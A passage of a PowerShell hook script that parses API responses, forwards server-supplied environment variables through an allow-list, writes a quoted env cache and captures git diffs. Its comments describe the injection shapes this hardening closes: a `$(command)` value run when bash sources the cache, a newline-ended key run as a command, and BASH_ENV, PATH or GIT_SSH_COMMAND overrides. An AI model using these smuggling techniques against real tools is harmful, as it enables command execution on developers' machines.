# `.hook` on claim responses, `.hooks[]` on /complete and /mark_reviewed),
# export every key into the Process environment (inherited by the bash -c
# children that run the sections), and write it to the env cache (D260:
# replacing any prior record for the keys this call writes) so
# follow-up agent commands (e.g. the after_goal PATCH) can still read the
# values. Keys the server omits export as empty strings. Mirrors the bash
# extract_response_payload / extract_hook_env / apply_env_lines /
# export_after_goal_env helpers — both scripts must agree on behavior.

# Peel the API payload out of Claude Code hook input. Same three shapes as
# Test-AfterGoalInResponse (which is rewritten on top of this function).
# Returns the parsed payload object, or $null when unparseable.
function Get-ResponsePayload {
    param([string]$InputJson)

    # (D118) Fast path — prefer the untruncated canonical response file.
    $fromFile = Read-CanonicalResponse
    if ($null -ne $fromFile) { return $fromFile }

    if (-not $InputJson) { return $null }

    try {
        $parsed = $InputJson | ConvertFrom-Json
    } catch {
        return $null
    }

    if ($parsed.PSObject.Properties.Name -notcontains 'tool_response') { return $null }

    $resp = $parsed.tool_response
    if (-not $resp) { return $null }

    $payload = $null

    if ($resp -is [PSCustomObject] -and $resp.PSObject.Properties.Name -contains 'stdout') {
        # Shape 1: {"stdout":"<json>"} wrap (Claude Code Bash tool). A truncated
        # stdout fails to parse and MUST resolve to $null (not the wrapper) so
        # the D119 fresh call fires — hence elseif, never a fall-through to the
        # raw-object shape below.
        try { $payload = $resp.stdout | ConvertFrom-Json } catch { $payload = $null }
    } elseif ($resp -is [string]) {
        # Shape 2: tool_response is itself a JSON-encoded string.
        try { $payload = $resp | ConvertFrom-Json } catch { $payload = $null }
    } elseif ($resp -is [PSCustomObject]) {
        # Shape 3: raw API JSON object directly (other harnesses).
        $payload = $resp
    }

    # (W1086) Shape 4: persisted-output file fallback. When the response is
    # large, Claude Code writes the tool output to a file and leaves only a
    # "Full output saved to: <path>" notice in stdout. Recover the API JSON by
    # reading that file — an existing regular file parsed with ConvertFrom-Json
    # only; never invoked, dot-sourced, or written.
    if ($null -eq $payload) {
        $notice = $null
        if ($resp -is [PSCustomObject] -and $resp.PSObject.Properties.Name -contains 'stdout') {
            $notice = [string]$resp.stdout
        } elseif ($resp -is [string]) {
            $notice = $resp
        }
        if ($notice -and ($notice -imatch 'saved to')) {
            $noticeLine = ($notice -split "`n" | Where-Object { $_ -imatch 'saved to' } | Select-Object -First 1)
            if ($noticeLine) {
                $persistPath = '/' + ($noticeLine -replace '^[^/]*/', '')
                $persistPath = ($persistPath.TrimEnd()) -replace '"$', ''
                if (Test-Path -LiteralPath $persistPath -PathType Leaf) {
                    try {
                        $payload = (Get-Content -LiteralPath $persistPath -Raw -ErrorAction SilentlyContinue | ConvertFrom-Json)
                    } catch {
                        $payload = $null
                    }
                }
            }
        }
    }

    return $payload
}

# Collect the env object of the named hook entry as an ordered map. Keys must
# be valid shell identifiers — anything else is dropped, because the values
# reach a bash -c child via the environment and the cache loader is
# line-based. HOOK_NAME is excluded (the executor routes on its own value; a
# cached HOOK_NAME line would misroute later invocations). TASK_BASE_REF is
# excluded (client-only diff anchor owned by the claim branch).
# (D275) The documented hook-env names, from the Variable Inventory in
# skills/stride-workflow/hook-execution.md. Kept in lockstep with the bash
# twin's STRIDE_HOOK_ENV_ALLOW; the two lists must hold the same 17 names.
# The list itself, $script:StrideHookEnvAllow, stands above the cache loader, which
# reads it too.

function Get-HookEnvFromPayload {
    param($Payload, [string]$HookEntryName)

    $envMap = [ordered]@{}
    if ($null -eq $Payload) { return $envMap }

    # Piped, not .Properties.Name: a number, true or {} has no properties, and
    # strict mode then stops the hook.
    $payloadProps = @($Payload.PSObject.Properties | ForEach-Object { $_.Name })
    $entries = @()
    if (($payloadProps -contains 'hooks') -and $Payload.hooks) {
        $entries += @($Payload.hooks)
    }
    if (($payloadProps -contains 'hook') -and $Payload.hook -is [PSCustomObject]) {
        $entries += $Payload.hook
    }

    foreach ($entry in $entries) {
        if (-not ($entry -is [PSCustomObject])) { continue }
        if ($entry.PSObject.Properties.Name -notcontains 'name') { continue }
        if ($entry.name -ne $HookEntryName) { continue }
        if ($entry.PSObject.Properties.Name -notcontains 'env') { continue }
        $envObj = $entry.env
        if (-not ($envObj -is [PSCustomObject])) { continue }
        foreach ($prop in $envObj.PSObject.Properties) {
            $key = $prop.Name
            # (D280) \z, not $ — the house rule this file states for
            # Get-TaskRecordKey and Read-TaskRecord, and for the same reason:
            # .NET's $ ALSO matches immediately before a trailing newline, so a
            # server key of "FOO`n" passed this gate and was concatenated
            # unescaped into "$key=", producing a bare `FOO` line that bash
            # executed as a command name while it sourced the cache (until D600).
            if ($key -notmatch '^[A-Za-z_][A-Za-z0-9_]*\z') { continue }
            # (D226) Fenced by PREFIX, not equality. D142 excluded
            # TASK_BASE_REF as a client-only diff anchor; D226 added
            # TASK_BASE_REF_OWNER, _UNPROVEN, _TRUSTED and the per-task
            # TASK_BASE_REF_<id> records to that same family, and each one
            # defeats a different precedence rule in the base selection. A
            # server-supplied hook-env block must not be able to steer the
            # guard's own inputs.
            # `-like` is case-INsensitive here DELIBERATELY, where the bash
            # twin's jq startswith() is case-sensitive. Windows environment
            # variables are case-insensitive, so a `Task_Base_Ref_100` key
            # WOULD be found by GetEnvironmentVariable('TASK_BASE_REF_100');
            # bash variables are case-sensitive, so the same key is inert
            # there. Do not harmonize these — making this one case-sensitive
            # re-opens the hole it closes.
            # (D273) TASK_NARROWED and TASK_BASE_AT are fenced here for parity
            # with the bash twin, where an unfenced server-supplied verdict or
            # claim stamp could steer the self-heal into under-reporting.
            # (W2102) THIS FENCE IS NOW LOAD-BEARING, not a parity gesture.
            # When it was written this port read none of these families and the
            # keys were inert either way. The narrowing engine now READS them -
            # Test-AnotherOpenWindowExists takes window heads from the process
            # environment, which is exactly what this fence keeps a server
            # response out of - so a gap here would let a forged head or stamp
            # steer attribution rather than sit unused. TASK_OWNED is added for the same reason and
            # in the same breath: the bash twin has fenced it since D255, this
            # side never did, and a parity claim that skipped it would be
            # false the moment anyone relied on it.
            # (D273) STRIDE_* is fenced alongside them: the executor's own
            # tuning knobs are client-owned by definition and none is meant to
            # arrive from the server.
            # (D258) TASK_HEAD_REF completes the set: it was the last of the
            # five client-owned record families left unfenced on both sides.
            # A forged head ref defines where a task's window closes, so it
            # steers commit attribution — and it is durable, because a record
            # forged for a task OTHER than the completing one is never
            # repaired. (W2102) Fenced for parity when written, and now for
            # its own sake: the attribution engine reads head records to bound
            # every window it classifies, so an unfenced one would decide which
            # commits this task is credited with.
            # (D275) ALLOW-list, replacing the deny-list that stood here. What
            # gets past this point is exported straight into the Process
            # environment by Set-HookEnv, so the dangerous set is open-ended —
            # BASH_ENV, PATH, GIT_SSH_COMMAND and the rest all passed the old
            # filter. Enumerating the documented names instead means a key the
            # server invents is excluded because it is absent from the list,
            # not because someone remembered to name it.
            #
            # Case-INSENSITIVE on purpose, and this is the half that has no
            # bash equivalent: Windows environment variable names are
            # case-insensitive, so 'Path' and 'PATH' are the same variable, and
            # a case-sensitive test would admit 'pAtH' as an unrecognised key
            # and then have it collide with PATH on assignment. -contains on a
            # string array is case-insensitive by default, which is the
            # behaviour wanted here rather than an oversight — the same reason
            # the deny-list it replaces used -like.
            #
            # HOOK_NAME stays out: the executor owns it and sets it around the
            # section run. The five client-owned record families and STRIDE_*
            # need no clause now — they are simply not on the list.
            if ($script:StrideHookEnvAllow -notcontains $key) { continue }
            $envMap[$key] = [string]$prop.Value
        }
        break
    }

    return $envMap
}

# (W1454) Server-supplied timeout (milliseconds) for the named hook entry —
# sibling of Get-HookEnvFromPayload, selecting `timeout` instead of `env`.
# Returns [long] milliseconds, or $null when absent/invalid (documented
# defaults apply).
function Get-HookTimeoutMsFromPayload {
    param($Payload, [string]$HookEntryName)

    if ($null -eq $Payload) { return $null }

    # Piped, not .Properties.Name: a number, true or {} has no properties, and
    # strict mode then stops the hook.
    $payloadProps = @($Payload.PSObject.Properties | ForEach-Object { $_.Name })
    $entries = @()
    if (($payloadProps -contains 'hooks') -and $Payload.hooks) {
        $entries += @($Payload.hooks)
    }
    if (($payloadProps -contains 'hook') -and $Payload.hook -is [PSCustomObject]) {
        $entries += $Payload.hook
    }

    foreach ($entry in $entries) {
        if (-not ($entry -is [PSCustomObject])) { continue }
        if ($entry.PSObject.Properties.Name -notcontains 'name') { continue }
        if ($entry.name -ne $HookEntryName) { continue }
        if ($entry.PSObject.Properties.Name -notcontains 'timeout') { return $null }
        $t = $entry.timeout
        if ($t -is [int] -or $t -is [long] -or $t -is [double]) {
            $ms = [long][math]::Floor([double]$t)
            if ($ms -gt 0) { return $ms }
        }
        return $null
    }
    return $null
}

# (W1454) Resolve the section budget in seconds. Precedence:
#   STRIDE_HOOK_TIMEOUT_OVERRIDE (integer seconds; test/ops escape hatch)
#   > server hook-entry timeout (ms, rounded up to whole seconds)
#   > documented default (600s for every section — parser.md's table).
# (D229) These are HANG DETECTORS, not performance gates. A developer's
# .stride.md commands are theirs; the executor must never kill one for being
# slow. Sized well above every measured legitimate run — cold before_doing 80s,
# cold after_doing 138s (200s+ with coverage), ~1.9x that again under load.
# Clamped to 890s so no inner budget can reach the 900s hooks.json outer
# ceiling. after_doing runs at PRE phase — no tool_response exists yet, so it
# always resolves to the documented 600s default.
function Resolve-SectionBudget {
    param([string]$Section)

    $budget = [long]0
    $override = [System.Environment]::GetEnvironmentVariable('STRIDE_HOOK_TIMEOUT_OVERRIDE', 'Process')
    if ($override -and $override -match '^\d+$' -and [long]$override -gt 0) {
        $budget = [long]$override
    } else {
        $ms = Get-HookTimeoutMsFromPayload -Payload $script:responsePayload -HookEntryName $Section
        if ($ms) { $budget = [long][math]::Ceiling($ms / 1000.0) }
    }
    if ($budget -le 0) {
        $budget = 600
    }
    if ($budget -gt 890) { $budget = 890 }
    return [int]$budget
}

# Export a map into the Process environment (inherited by the bash -c
# children that run sections) and write it to the env cache, best-effort
# (D260: replace-in-place for the keys each call writes, not an append),
# so the values survive for follow-up agent commands. The cache loader is
# line-based, so embedded newlines are collapsed to spaces in the cached
# copy — the process env keeps the exact value. SetEnvironmentVariable
# involves no shell parsing, so crafted values have no injection surface
# here. Never echoes values to stdout/stderr.
function Set-HookEnv {
    # (D289) -AlsoDropPattern lets a caller fold ITS own key drop into this
    # function's single write, instead of making a second rewrite of its own.
    # See the note in the filter below, and Set-AfterGoalEnv, its one user.
    param($EnvMap, [string]$AlsoDropPattern)

    # (D289) NOTE FOR -AlsoDropPattern CALLERS: this early return skips the
    # cache write entirely, so a caller folding its own drop into this one gets
    # NO drop when the map is empty. Set-AfterGoalEnv, its only user, is safe
    # because its defaults loop puts all four GOAL_* keys into the map before
    # calling - Count is never below 4 there. A future caller passing a pattern
    # with a possibly-empty map would silently lose its drop; the coupling is
    # recorded here and at that call site rather than left to be rediscovered.
    if ($null -eq $EnvMap -or $EnvMap.Count -eq 0) { return }

    $cacheLines = @()
    foreach ($key in @($EnvMap.Keys)) {
        $value = [string]$EnvMap[$key]
        [System.Environment]::SetEnvironmentVariable($key, $value, 'Process')
        if ($value -eq '') {
            # SetEnvironmentVariable('', 'Process') DELETED the variable —
            # remember the key so sections still see it defined-but-empty.
            if ($script:StrideEmptyEnvKeys -notcontains $key) {
                $script:StrideEmptyEnvKeys += $key
            }
        } else {
            $script:StrideEmptyEnvKeys = @($script:StrideEmptyEnvKeys | Where-Object { $_ -ne $key })
        }
        # (D280) Flatten THEN quote — both, in that order, and neither is
        # redundant. The flatten (W1453) stops a value becoming a second
        # physical line, which this port's line-oriented loader and every
        # prefix filter below would misread as a record of its own. The quote
        # stops bash INTERPRETING the value when it sources the file: without
        # it a server-supplied `$(command)` executes at source time, which is
        # the defect D280 exists to close. Order matters only in that the
        # flatten must not run over the escaped form, where it could rewrite a
        # newline that quoting had already made safe to keep.
        # (D281) IN boundary — see THE STORAGE PROJECTION. Server-supplied
        # values routinely carry non-ASCII, so this one is load-bearing rather
        # than belt-and-braces.
        $cacheLines += "$key=" + (ConvertTo-ShSingleQuoted -Value (ConvertTo-CacheByteString -Value (ConvertTo-FlatEnvValue -Value $value)))
    }
    # (D260) Replace-in-place for the keys THIS call writes, rather than a bare
    # append. Appending left two lines per identity key after a single
    # parseable claim — the rewrite wrote the data block's values, this wrote
    # the env block's — so a first-match reader and a sourcing reader
    # disagreed whenever the two blocks skewed, and within a claim window every
    # later post hook added another copy. The forwarded env value wins, which
    # is what the export above has already put in the process env, so no
    # section can observe the change; only the cache stops contradicting
    # itself. Keys this call does not write are passed through untouched,
    # including all five per-task record families.
    #
    # A plain line filter is correct here, unlike in the bash twin, because the
    # newline flattening above means a cache line on this side is always a
    # whole record. Best-effort throughout: on any failure the export has
    # already succeeded and the previous cache is left intact.
    # (D289) Under the compare-and-swap. This is the busiest unguarded caller -
    # every one of the five hooks reaches it - so it is the one most likely to
    # be the writer that discards a concurrent record write.
    try {
        $written = @($EnvMap.Keys)
        Invoke-EnvCacheRewrite -What 'the hook env' -Build {
            param($before)
            $kept = @()
            if ($null -ne $before) {
                # (D280 r2) Pass-through re-emit — Get-EnvCacheLine, not
                # Get-Content, so a CR-bearing line authored elsewhere cannot be
                # split into fragments this filter then keeps and promotes.
                $g280recsH = Split-EnvCacheRecord
                if (-not $g280recsH.Ok) { throw 'env cache ends inside a quoted value' }
                $kept = @($g280recsH.Records | Where-Object {
                    $idx = $_.IndexOf('=')
                    if ($idx -lt 1) { return $true }
                    $k = $_.Substring(0, $idx)
                    if ($written -contains $k) { return $false }
                    # (D289) The caller's own extra drop, applied in the SAME
                    # filter as this one so the two become a single write under
                    # a single compare-and-swap. Set-AfterGoalEnv used to make
                    # its GOAL_* drop as a separate rewrite immediately before
                    # calling here; guarding those two independently would have
                    # been worse than leaving them alone, because a collision on
                    # either half would abandon that half on its own.
                    if ($AlsoDropPattern -and $k -match $AlsoDropPattern) { return $false }
                    return $true
                })
            }
            return @(@($kept) + @($cacheLines))
        } | Out-Null
    } catch {
        # Best-effort cache write — export already succeeded.
    }
}

# after_goal env: export what the server supplied, default every documented
# GOAL_* key it omitted to an empty string (defined-but-empty, never an
# error), and fall back to the completed task's parent_id from the same
# response payload when GOAL_ID itself is missing or empty. The fallback is
# response-local — the executor still never queries the API for goal state.
function Set-AfterGoalEnv {
    param($Payload)

    $envMap = Get-HookEnvFromPayload -Payload $Payload -HookEntryName 'after_goal'

    foreach ($key in @('GOAL_ID', 'GOAL_IDENTIFIER', 'GOAL_TITLE', 'GOAL_DESCRIPTION')) {
        if (-not $envMap.Contains($key)) { $envMap[$key] = '' }
    }

    # Parent-id fallback: the server built the after_goal env from the
    # completed child task and omitted GOAL_ID (or sent it empty). The parent
    # id in the same response's data object IS the goal id.
    if (-not $envMap['GOAL_ID'] -and $null -ne $Payload) {
        $parentId = $null
        $payloadProps = @($Payload.PSObject.Properties | ForEach-Object { $_.Name })
        if (($payloadProps -contains 'data') -and $Payload.data -and
            ($Payload.data.PSObject.Properties.Name -contains 'parent_id')) {
            $parentId = $Payload.data.parent_id
        } elseif ($payloadProps -contains 'parent_id') {
            $parentId = $Payload.parent_id
        }
        if ($null -ne $parentId -and "$parentId") { $envMap['GOAL_ID'] = "$parentId" }
    }

    # (D257) Drop any GOAL_* lines a PREVIOUS after_goal run in this same claim
    # window left behind, so the write below leaves exactly one record per key.
    # Set-HookEnv appended unconditionally then, and nothing truncates the cache
    # between two after_goal runs, so without this a first-match reader and a
    # sourcing reader disagree — and worse, a first-match reader stitches this
    # run's GOAL_ID to the previous run's GOAL_IDENTIFIER, naming the wrong
    # goal in whatever the section builds.
    #
    # (D260) Set-HookEnv now replaces in place for the keys each call writes,
    # and on THIS port that makes this filter FULLY redundant — state it
    # accurately rather than borrowing the bash twin's reasoning, because the
    # orderings differ and only one of the two comments can be right about
    # each. Here the defaults loop puts all four GOAL_* keys into $envMap, the
    # parent-id fallback assigns into that same map, and only then is
    # Set-HookEnv called — so its collapse, keyed on $EnvMap.Keys, already
    # covers every GOAL_* key including the fallback's. The bash twin's
    # equivalent block is genuinely NOT redundant, because there
    # apply_env_lines runs BEFORE the fallback and the fallback assigns only a
    # shell variable — so without it the bash cache would keep the empty
    # default while its process env held the parent id.
    #
    # Retained anyway, as defence in depth and nothing more: it is the D257
    # guarantee's local guard, and deleting it would make D257 depend entirely
    # on a shared function three hundred lines away that a later refactor could
    # narrow without anyone rechecking after_goal. It costs one filtered read.
    #
    # This port's exposure is only ACROSS runs: Get-HookEnvFromPayload builds
    # one map per run and a hashtable cannot hold a duplicate key, so no single
    # run can emit two lines for the same key. That is why the guard belongs
    # here and not in Set-HookEnv.
    #
    # A plain line filter is correct HERE, unlike in the bash twin, because
    # Set-HookEnv already flattens newlines to spaces before writing — so a
    # cache line is always a whole record on this side, and a multi-line value
    # cannot be split across lines for the filter to corrupt. Do not copy this
    # simpler shape back into stride-hook.sh, which needs quote-state parsing.
    #
    # Scoped to the four GOAL_* keys.
    #
    # (D260) This paragraph used to end "Never move this into Set-HookEnv,
    # which is shared by all five hooks" — and D260 then put an equivalent
    # collapse there deliberately, so the prohibition is amended rather than
    # left standing against the code. What it was protecting was correct: a
    # BLANKET rewrite in a function every hook shares would have been wrong.
    # What Set-HookEnv does now is narrower — it replaces only the keys the
    # calling hook is itself writing in that call, so every other key, and
    # every other hook's keys, are still passed through untouched. That is the
    # distinction that makes the shared placement safe, and it is why the
    # duplicate-per-post-hook accumulation could be fixed once instead of
    # per-hook.
    # Routed through Write-EnvCache, not a direct Set-Content, for the same
    # reason every other rewrite on this side is: it stages to a temp file and
    # moves it into place, so a failure or a kill inside the write window
    # leaves the PREVIOUS cache intact rather than a truncated one. A direct
    # truncate-then-write here could lose TASK_BASE_REF and the per-task
    # records to a kill, which is a far worse outcome than the duplicate this
    # is cleaning up. The bash twin routes through write_env_cache for the
    # same reason.
    # (D289) This used to be a SEPARATE rewrite of its own, immediately before
    # the Set-HookEnv call below - two whole-file replaces back to back, each
    # reading the cache afresh. Guarding them independently would have made
    # things worse rather than better: a collision on the first would abandon
    # the GOAL_* drop while the second still committed, and a collision on the
    # second would abandon the export while the drop had already landed. So the
    # two are now ONE write under ONE compare-and-swap, with this function's
    # drop expressed as an argument to the write that was already happening.
    #
    # The D257 guarantee this local guard exists to hold is unchanged, and so
    # is the reason it is stated HERE rather than left to Set-HookEnv's own
    # collapse: the pattern is named at this site, so a later refactor that
    # narrowed the shared function would still have to come past this line.
    #
    # (D289) This depends on $envMap being non-empty: Set-HookEnv early-returns
    # on an empty map and would then apply no drop at all. Safe here because the
    # defaults loop above puts all four GOAL_* keys in unconditionally, so the
    # count is never below four - stated because it is a real coupling and the
    # early return is three hundred lines away.
    Set-HookEnv -EnvMap $envMap -AlsoDropPattern '^(GOAL_ID|GOAL_IDENTIFIER|GOAL_TITLE|GOAL_DESCRIPTION)$'
}

# (W1453) Forward the server-supplied hook env for the routed hook. Applied
# AFTER the cache load so server-supplied keys override stale cached values;
# keys the server does not supply keep their cached values. PreToolUse (pre
# phase) has no tool_response yet, so this is post-only.
$afterGoalRouted = $false
$responsePayload = $null
if ($Phase -eq 'post') {
    $responsePayload = Get-ResponsePayload -InputJson $RawInput
    Set-HookEnv -EnvMap (Get-HookEnvFromPayload -Payload $responsePayload -HookEntryName $HookName)
    # (W2123) Record the loop state for a successful completion. Self-gates on
    # HookName=before_review; best-effort, never fatal to the completion.
    Write-LoopStateForCompletion -InputJson $RawInput -ResponsePayload $responsePayload
}

# ============================================================================
# (W2100) The changed-files CAPTURE engine — the BUILD half.
#
# Before this, stride-hook.ps1 only ever PUT a .stride-changed-files.json that
# some other process had written. On native Windows that process is nobody:
# stride-hook.sh:118 execs this script and exits, so a native-Windows run
# produced no snapshot at all, silently. These functions mirror
# stride-hook.sh's capture_changed_files and expand_own_ranges.
#
# Windows PowerShell 5.1 is the shipping host, so nothing here may use a 7-only
# construct. Two traps are load-bearing and are called out at their sites:
# ConvertTo-Json -AsArray does not exist on 5.1, and Set-Content -Encoding UTF8
# writes a BOM there.
# ============================================================================

# Run a git command whose stdout must survive byte-for-byte, via --output.
#
# Why not `@(& git ...)`: PowerShell splits native stdout into lines and drops
# the CR of every CRLF, so a CRLF diff would come back subtly wrong and its
# truncation line count with it. It also re-decodes through
# [Console]::OutputEncoding, mangling non-ASCII paths. Routing git's own
# --output to a temp file and reading the bytes avoids both.
#
# The temp is staged in the project's .stride/ directory, which inherits that
# directory's permissions and is hard-excluded from the capture by the
# ^\.stride/ rule, so it can never surface as an entry in the snapshot being
# built. It is deliberately NOT the system temp: see the body for why.
#
# Returns @{ Ok = [bool]; Text = [string] } and never throws. -AllowExit1 is for
# `git diff`'s "files differ" status, which is success for our purposes.
function Invoke-GitCapture {
    param([string[]]$GitArgs, [switch]$AllowExit1)
    # Stage in .stride/, NOT the system temp. git's --output creates the file at
    # 0666-minus-umask, so on POSIX hosts (Linux CI, WSL, contributor machines)
    # a world-readable /tmp would briefly expose every file's unified diff — the
    # accidentally-committed secret this capture is explicitly bounded against
    # included. The bash twin does not have that property: mktemp gives it 0600.
    # .stride/ inherits the project directory's permissions, is already hard-
    # excluded from the capture by the ^\.stride/ rule so it can never surface
    # as an entry, and is the same staging location Write-EnvCache uses.
    # No system-temp fallback. If .stride/ cannot be created the snapshot cannot
    # be written either — Write-ChangedFilesSnapshot targets the same project
    # directory — so falling back would relocate raw diff content into a
    # world-readable directory in exchange for nothing. Fail this one capture
    # instead; the caller degrades to '[]'.
    #
    # -PathType Container, not a bare Test-Path: a stray FILE named .stride
    # would otherwise satisfy the guard, skip the New-Item, and silently empty
    # every capture from then on.
    $stageDir = Get-StrideDir
    try {
        if (-not (Test-Path -LiteralPath $stageDir -PathType Container)) {
            New-Item -ItemType Directory -Path $stageDir -Force -ErrorAction Stop | Out-Null
        }
    } catch {
        return @{ Ok = $false; Text = '' }
    }
    # Prefixed so a kill-orphaned temp is identifiable as ours and sweepable,
    # rather than an unexplained 8.3 name a `git add -A` gate might commit.
    # Mirrors Write-EnvCache's `env-cache.` convention.
    $tmp = Join-Path $stageDir ('capture.' + [System.IO.Path]::GetRandomFileName())
    try {
        # --output MUST be inserted right after the subcommand, never appended:
        # everything after a `--` separator is a PATHSPEC, so an appended
        # --output=<file> is silently read as a filename and the diff comes back
        # empty rather than failing.
        $full = @()
        if ($GitArgs.Count -gt 0) {
            $full = @($GitArgs[0], "--output=$tmp")
            if ($GitArgs.Count -gt 1) { $full = $full + $GitArgs[1..($GitArgs.Count - 1)] }
        } else {
            $full = @("--output=$tmp")
        }
        & git -C $ProjectDir @full 2>$null | Out-Null
        $code = $LASTEXITCODE
        $ok = ($code -eq 0) -or ($AllowExit1 -and $code -eq 1)
        if (-not $ok) { return @{ Ok = $false; Text = '' } }
        if (-not (Test-Path -LiteralPath $tmp -PathType Leaf)) { return @{ Ok = $true; Text = '' } }
        $enc = New-Object System.Text.UTF8Encoding($false)
        return @{ Ok = $true; Text = [System.IO.File]::ReadAllText($tmp, $enc) }
    } catch {
        return @{ Ok = $false; Text = '' }
    } finally {
        try { if (Test-Path -LiteralPath $tmp -PathType Leaf) { Remove-Item -LiteralPath $tmp -Force -ErrorAction SilentlyContinue } } catch { }
    }
}

# Invoke-GitCapture plus bash's trailing-newline strip.
#
# The regex matches \n ONLY, never \r?\n: bash's $( ) strips trailing newlines
# and leaves any trailing \r in place, and this must match it byte for byte.
function Get-GitDiffBody {
    param([string[]]$GitArgs, [switch]$AllowExit1)
    $r = Invoke-GitCapture -GitArgs $GitArgs -AllowExit1:$AllowExit1
    if (-not $r.Ok) { return '' }
    return ($r.Text -replace "\n+$", '')
}

# Split NUL-delimited git output. Used for every -z call, because splitting on
# whitespace or newlines mis-parses paths containing spaces or newlines, and
# git quotes such paths when -z is absent.
function Split-NulList {
    param([string]$Text)
    if (-not $Text) { return @() }
    return @($Text.Split([char]0) | Where-Object { $_ -ne '' })
}

# Neutralize a value before it reaches stderr.
#
# Several notices print values that came from the filesystem or from
# .stride-env-cache, which is loaded with no key allow-list and no value
# validation — so ESC can rewrite the agent's terminal and CR/LF can forge
# additional "stride-hook:" lines, including a forged REFUSING or success line,
# in the one output channel a refused or dropped capture has. Every such value
# goes through here rather than each site remembering.
function ConvertTo-PrintableForLog {
    param([string]$Value, [int]$MaxLength = 200)
    if ($null -eq $Value) { return '' }
    $sb = New-Object System.Text.StringBuilder
    foreach ($ch in $Value.ToCharArray()) {
        if ([int]$ch -lt 32 -or [int]$ch -eq 127) {
            [void]$sb.Append(('\x{0:X2}' -f [int]$ch))
        } else {
            [void]$sb.Append($ch)
        }
        # Bound the length too, so a multi-kilobyte forged value cannot flood
        # the log even once it is escaped.
        if ($sb.Length -ge $MaxLength) { [void]$sb.Append('...'); break }
    }
    return $sb.ToString()
}

# Defence in depth against a snapshot path escaping the repository root.
#
# git's own --name-only / ls-files output is already repo-relative with forward
# slashes and never absolute or ..-bearing, so this cannot fire on today's
# inputs. It mirrors the server's Kanban.Tasks.PathSafety, so a path that would
# be rejected at the API is dropped here with a note instead of shipped.
function Test-SafeRepoPath {
    param([string]$Path)
    if (-not $Path) { return $false }
    if ($Path.StartsWith('/') -or $Path.StartsWith('\')) { return $false }
    # Belt and braces alongside the `--` separators: a dash-leading path is what
    # git would read as an option, and `--output=` is only the most destructive
    # of several (-O orderfile, -I) it can reach. Rejecting the shape here means
    # a future call site that forgets its separator still cannot be steered.
    if ($Path.StartsWith('-')) { return $false }
    if ($Path -match '^[A-Za-z]:') { return $false }
    if ($Path.Contains('\')) { return $false }
    foreach ($seg in $Path.Split('/')) { if ($seg -eq '..') { return $false } }
    foreach ($ch in $Path.ToCharArray()) { if ([int]$ch -lt 32) { return $false } }
    return $true
}

# Parse `git diff --numstat -z` and return a hashtable of binary paths.
#
# Record grammar: an ordinary record is "added\tdeleted\tpath\0"; a rename or
# copy is "added\tdeleted\t\0" followed by "src\0dst\0". Binary is added and
# deleted both '-'.
#
# The -z form is deliberate. Plain --numstat prints a COMPACTED path for a
# rename ("a/{ => b}/f.md") that matches no path --name-only ever emits, so the
# bash twin's scan can never match a renamed file and a renamed BINARY escapes
# the placeholder. Taking the rename DESTINATION here fixes that; test 21aa
# pins the divergence.
function Get-NumstatBinarySet {
    param([string]$NumstatZ)
    $set = @{}
    if (-not $NumstatZ) { return $set }
    $fields = @($NumstatZ.Split([char]0))
    $i = 0
    while ($i -lt $fields.Count) {
        $rec = $fields[$i]
        if (-not $rec) { $i++; continue }
        $parts = $rec.Split([char]9)
        if ($parts.Count -lt 3) { $i++; continue }
        $added = $parts[0]
        $deleted = $parts[1]
        $path = $parts[2]
        if ($path -eq '') {
            # Rename/copy: the next two fields are src then dst.
            if (($i + 2) -lt $fields.Count) { $path = $fields[$i + 2] }
            $i += 3
        } else {
            $i++
        }
        if ($path -and $added -eq '-' -and $deleted -eq '-') { $set[$path] = $true }
    }
    return $set
}

# Expand an own-ranges list into a concatenated patch.
#
# Mirrors stride-hook.sh's expand_own_ranges. Each non-empty line is
# "<from> <to>"; the sentinel line is skipped. The pathspec MUST stay a
# separate trailing argument rather than being folded into $GitArgs — placed
# before the endpoints it silently yields an empty patch, which is the
# documented reason the bash helper exists as its own function.
# (W2102/D255) The owned set for the loop delta H0..H1: space-separated full
# SHAs in rev-list order (NEWEST FIRST), capped at 20; over the cap returns the
# OVERFLOW sentinel; identical or missing endpoints return '' (the empty
# record, which is a real answer rather than an absence). Mirror of bash's
# compute_owned_set.
#
# Newest-first is load-bearing, not incidental: Convert-OwnedSetToRange reads
# the LAST token as the oldest commit. Reverse the order and the range comes
# out backwards, git resolves it to nothing, and the resulting under-report
# looks exactly like a correct narrow one.
function Get-OwnedCommitSet {
    param([string]$H0, [string]$H1)
    if (-not $H0 -or -not $H1) { return '' }
    if ($H0 -eq $H1) { return '' }
    $shas = @()
    try {
        $shas = @(& git -C $ProjectDir rev-list "$H0..$H1" 2>$null | Where-Object { $_ })
    } catch { return '' }
    if ($LASTEXITCODE -ne 0) { return '' }
    if ($shas.Count -eq 0) { return '' }
    if ($shas.Count -gt 20) { return $script:StrideOwnedOverflow }
    return ($shas -join ' ')
}

# (W2102/D255) Convert a non-empty owned set into ONE "<oldest>^ <newest>" range
# line for Expand-OwnRanges. The set is contiguous by construction (a single
# H0..H1 delta), so one range covers it. Mirror of bash's owned_set_to_range.
#
# Returns '' — callers fall back — when the set is empty or OVERFLOW, or when
# the oldest commit's parent does not resolve (a root commit, or a rebase that
# already rewrote the SHAs away). Matching nothing over-reports, which is the
# documented safer failure.
function Convert-OwnedSetToRange {
    param([string]$Set)
    if (-not $Set) { return '' }
    if ($Set -eq $script:StrideOwnedOverflow) { return '' }
    $toks = @($Set -split '\s+' | Where-Object { $_ })
    if ($toks.Count -eq 0) { return '' }
    $newest = $toks[0]
    $oldest = $toks[$toks.Count - 1]
    if (-not $oldest) { return '' }
    $null = & git -C $ProjectDir rev-parse --verify "$oldest^" 2>$null
    if ($LASTEXITCODE -ne 0) { return '' }
    return ($oldest + '^ ' + $newest)
}

# (W2102/D273) The horizon that decides when an open window is too old to keep
# vouching in Test-AnotherOpenWindowExists. Mirror of bash's
# open_window_max_age_secs.
#
# Validated digits-only AND width-bounded, and the width bound is kept even
# though PowerShell has neither of bash's failure modes (no octal reading, no
# strtoimax overflow). The two executors must fall back on the same inputs, or
# a checkout shared between hosts narrows on one and not the other. Ten digits
# is ~317 years, well past any horizon anyone means.
function Get-OpenWindowMaxAgeSecs {
    $v = [System.Environment]::GetEnvironmentVariable('STRIDE_OPEN_WINDOW_MAX_AGE_SECS', 'Process')
    if (-not $v) { return '14400' }
    if ($v -notmatch '^[0-9]+\z') { return '14400' }
    if ($v.Length -gt 10) { return '14400' }
    return $v
}

# (W2102/D271+D273) TRUE when some task OTHER than $SelfTaskId has an OPEN
